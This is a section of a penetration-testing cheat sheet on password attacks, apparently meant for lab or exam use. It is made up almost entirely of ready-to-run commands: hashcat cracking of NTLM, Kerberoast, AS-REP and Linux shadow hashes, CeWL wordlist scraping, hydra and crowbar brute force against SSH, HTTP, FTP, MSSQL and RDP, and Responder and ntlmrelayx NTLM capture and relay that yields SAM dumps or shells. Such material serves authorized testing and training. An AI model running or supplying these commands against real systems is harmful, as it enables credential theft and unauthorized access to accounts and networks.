
## 🔐 🔑 Phase: Password Attacks

> [!CAUTION]
> **CREDENTIAL HYGIENE**
> Record every username, password, NTLM hash, ticket, SPN, and source immediately. Track where each credential is valid.
>


### [ ] Hash Identification

> [!EXAMPLE]
> **Hash Identification**
>
```
hashid <HASH>
hash-identifier   # interactive
# Online: https://hashes.com/en/tools/hash_identifier

# Common hash types:
# $1$    → MD5crypt       (-m 500)
# $2y$   → bcrypt         (-m 3200)
# $5$    → SHA256crypt    (-m 7400)
# $6$    → SHA512crypt    (-m 1800)
# 32 hex → NTLM           (-m 1000) or MD5 (-m 0)
# NTLM always 32 char hex, no salt

```


### [ ] Hashcat Modes Reference

> [!EXAMPLE]
> **Hashcat Modes Reference**
>
```
# hashcat -m <MODE> hashfile.txt wordlist.txt [rules]
# Modes:
    0     → MD5
    100   → SHA1
    1000  → NTLM         (Windows local hashes)
    1400  → SHA256
    1800  → SHA512crypt  (Linux /etc/shadow $6$)
    500   → MD5crypt     (Linux /etc/shadow $1$)
    3200  → bcrypt       ($2a$, $2b$, $2y$)
    5600  → NetNTLMv2    (Responder capture)
    5500  → NetNTLMv1
    13100 → Kerberoast   (TGS-REP)
    18200 → AS-REP       (AS-REP roast)
    22000 → WPA2-PBKDF2

# Examples:
hashcat -m 1000 ntlm.txt rockyou.txt                          # NTLM
hashcat -m 5600 netntlm.txt rockyou.txt                       # NetNTLMv2
hashcat -m 13100 tgs.txt rockyou.txt -r rules/best64.rule     # Kerberoast
hashcat -m 18200 asrep.txt rockyou.txt                        # AS-REP
hashcat -m 1800 shadow.txt rockyou.txt                        # Linux SHA512
# Rule files:
/usr/share/hashcat/rules/best64.rule
/usr/share/hashcat/rules/d3ad0ne.rule
/usr/share/hashcat/rules/OneRuleToRuleThemAll.rule  # most comprehensive

```


### [ ] Custom Wordlists

> [!EXAMPLE]
> **Custom Wordlists**
>
```
# CeWL — scrape target website for words:
cewl http://<TARGET_IP> -m 5 -d 3 -w cewl.txt
cewl http://<TARGET_IP> -m 5 -d 3 --with-numbers -w cewl_nums.txt

# Username generation from full names:
# If you find "John Smith":
john          smith         jsmith
j.smith       johnsmith     smithjohn
john.smith    J.Smith       John.Smith

# Mutate wordlist with hashcat rules:
hashcat --stdout wordlist.txt -r rules/best64.rule > mutated.txt

```


### [ ] Online Brute Force

> [!EXAMPLE]
> **Online Brute Force**
>
```
# SSH:
hydra -l root -P rockyou.txt ssh://<TARGET_IP> -t 4 -V
# HTTP POST:
hydra -l admin -P rockyou.txt <TARGET_IP> http-post-form \
    "/login.php:username=^USER^&password=^PASS^:Invalid"
# HTTP Basic Auth:
hydra -l admin -P rockyou.txt http-get://<TARGET_IP>/admin/
# FTP:
hydra -L users.txt -P rockyou.txt ftp://<TARGET_IP> -t 10
# MSSQL:
hydra -l sa -P rockyou.txt mssql://<TARGET_IP>
# RDP:
crowbar -b rdp -s <TARGET_IP>/32 -u administrator -C rockyou.txt

# nxc for SMB/WinRM:
nxc smb <TARGET_IP> -u users.txt -p passwords.txt --no-bruteforce
nxc winrm <TARGET_IP> -u users.txt -p passwords.txt

```


### [ ] NTLM Capture & Relay

> [!EXAMPLE]
> **NTLM Capture & Relay**
>
```
# Capture via Responder (wait for connections):
sudo responder -I tun0 -wv
# Crack captured NetNTLMv2:
hashcat -m 5600 Responder/logs/HTTP-NTLMv2-*.txt rockyou.txt

# NTLM Relay (SMB signing disabled targets):
# Step 1: Check signing:
nxc smb <SUBNET>/24 -u '' -p '' --gen-relay-list unsigned.txt
# Step 2: Run relay (disable Responder SMB/HTTP):
sudo python3 ntlmrelayx.py -tf unsigned.txt -smb2support
# Step 3: Trigger authentication (click link, run MSSQL UNC, etc.)
# Gets: SAM dump, or shell, or user creation depending on priv

# With interactive shell option:
sudo python3 ntlmrelayx.py -tf unsigned.txt -smb2support -i
# After hit: nc 127.0.0.1 <RELAY_PORT>

```


---

